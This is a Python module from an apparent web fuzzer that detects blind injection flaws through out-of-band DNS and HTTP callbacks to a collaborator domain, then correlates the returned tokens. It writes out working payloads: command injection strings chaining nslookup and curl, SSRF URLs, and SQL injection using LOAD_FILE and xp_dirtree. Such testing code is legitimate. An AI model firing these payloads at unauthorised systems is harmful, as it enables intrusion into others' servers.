"""
    Out-of-band (OOB) detection.

    Some injection is blind: the response never changes, but the server can be
    made to reach out to a host you control (a DNS lookup or an HTTP request).
    This module mints a unique subdomain per injection point under a collaborator
    domain (`--oob-host`, e.g. an interactsh or Burp Collaborator domain), fires
    payloads that make a vulnerable target call home, and then correlates which
    tokens were seen.

    Correlation is pluggable. With `--oob-poll URL` (a collaborator that returns
    the subdomains/tokens it has seen as JSON) hits are confirmed automatically;
    without it the token->injection-point map is written to the report so the
    operator can check their collaborator by hand.
"""

import logging
import re

from uuid import uuid4

from ..core.reporting import Finding

log = logging.getLogger(__name__)


def mint_token(prefix="fz"):
    """A short, unique, DNS-safe correlation token."""
    return prefix + uuid4().hex[:12]


def oob_payloads(fqdn, classes=None):
    """
        Payloads that make a vulnerable target reach out to `fqdn`, grouped by
        class. Returns [(class, payload), ...].
    """
    want = set(classes or ("cmdi", "ssrf", "sqli"))
    out = []

    if "cmdi" in want:
        # Blind OS command injection: force a DNS lookup / HTTP callout.
        for sep in (";", "|", "&&", "\n"):
            out.append(("cmdi", "%s nslookup %s" % (sep, fqdn)))
            out.append(("cmdi", "%s curl http://%s/" % (sep, fqdn)))
        out.append(("cmdi", "$(nslookup %s)" % fqdn))
        out.append(("cmdi", "`nslookup %s`" % fqdn))

    if "ssrf" in want:
        # The value itself is a URL the server may fetch.
        out.append(("ssrf", "http://%s/" % fqdn))
        out.append(("ssrf", "https://%s/" % fqdn))
        out.append(("ssrf", "//%s/" % fqdn))

    if "sqli" in want:
        # Classic OOB SQLi: UNC path / LOAD_FILE make the DB resolve the host.
        out.append(("sqli", "' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\%s\\\\a'))-- -" % fqdn))
        out.append(("sqli", "'; EXEC master..xp_dirtree '\\\\%s\\a'-- -" % fqdn))
        out.append(("sqli", "' AND LOAD_FILE(CONCAT('\\\\\\\\%s\\\\a'))-- -" % fqdn))

    return out


class NullOOBClient:
    """No collaborator poll endpoint: nothing is ever auto-confirmed."""
    def poll(self):
        return set()


class HTTPOOBClient:
    """
        Poll a collaborator endpoint that returns the tokens/subdomains it has
        seen as JSON (a list, or an object with a 'tokens'/'results' list, or any
        JSON we can scan for known tokens). Works with a simple self-hosted
        interactsh-style sink; it does not speak interactsh's encrypted protocol.
    """
    def __init__(self, url, session, timeout=10):
        self.url = url
        self.session = session
        self.timeout = timeout

    def poll(self):
        try:
            resp = self.session.get(self.url, timeout=self.timeout)
        except Exception:
            log.debug("OOB poll failed for %s", self.url, exc_info=True)
            return set()
        text = resp.text or ""
        # Return the raw text; correlation scans it for each known token so we do
        # not depend on one collaborator's exact JSON shape.
        return text


def _seen(poll_result, token):
    if isinstance(poll_result, (set, list, tuple)):
        return any(token in str(x) for x in poll_result)
    return token in str(poll_result or "")


def run_oob(points, host, client=None, classes=None, path_label="oob"):
    """
        Fire OOB payloads at every injection point, record token->point, then
        ask the client which tokens were seen.

        Returns (findings, correlation) where correlation is a list of dicts
        {token, fqdn, param, class, payload} for the report, and findings holds a
        confirmed Finding per token the collaborator saw.
    """
    client = client or NullOOBClient()
    host = host.strip().lstrip(".")
    correlation = []

    # Build and send: one token per (point, class, payload) so a hit pinpoints
    # exactly which injection fired.
    token_map = {}
    for point in points:
        for cls, template in oob_payloads("{FQDN}", classes):
            token = mint_token()
            fqdn = "%s.%s" % (token, host)
            payload = template.replace("{FQDN}", fqdn)
            token_map[token] = {"token": token, "fqdn": fqdn, "param": point.param,
                                "class": cls, "payload": payload}
            try:
                point.send(payload)
            except Exception:
                log.debug("OOB send failed on %s", point.param, exc_info=True)
            correlation.append(token_map[token])

    result = client.poll()
    findings = []
    for token, rec in token_map.items():
        if _seen(result, token):
            f = Finding(
                type="oob",
                url=_point_url(points, rec["param"]),
                method="",
                param=rec["param"],
                payload=rec["payload"],
                indicator="oob_callback (%s)" % rec["class"],
                status_code=None,
                count=1,
                payload_samples=[rec["payload"]],
                response_snippet="callback to %s" % rec["fqdn"],
                confidence="confirmed",
            )
            f.evidence = {"oob_host": host, "fqdn": rec["fqdn"], "token": token,
                          "class": rec["class"]}
            setattr(f, "bail", True)
            findings.append(f)

    return findings, correlation


def _point_url(points, param):
    for p in points:
        if p.param == param:
            return p.url
    return ""
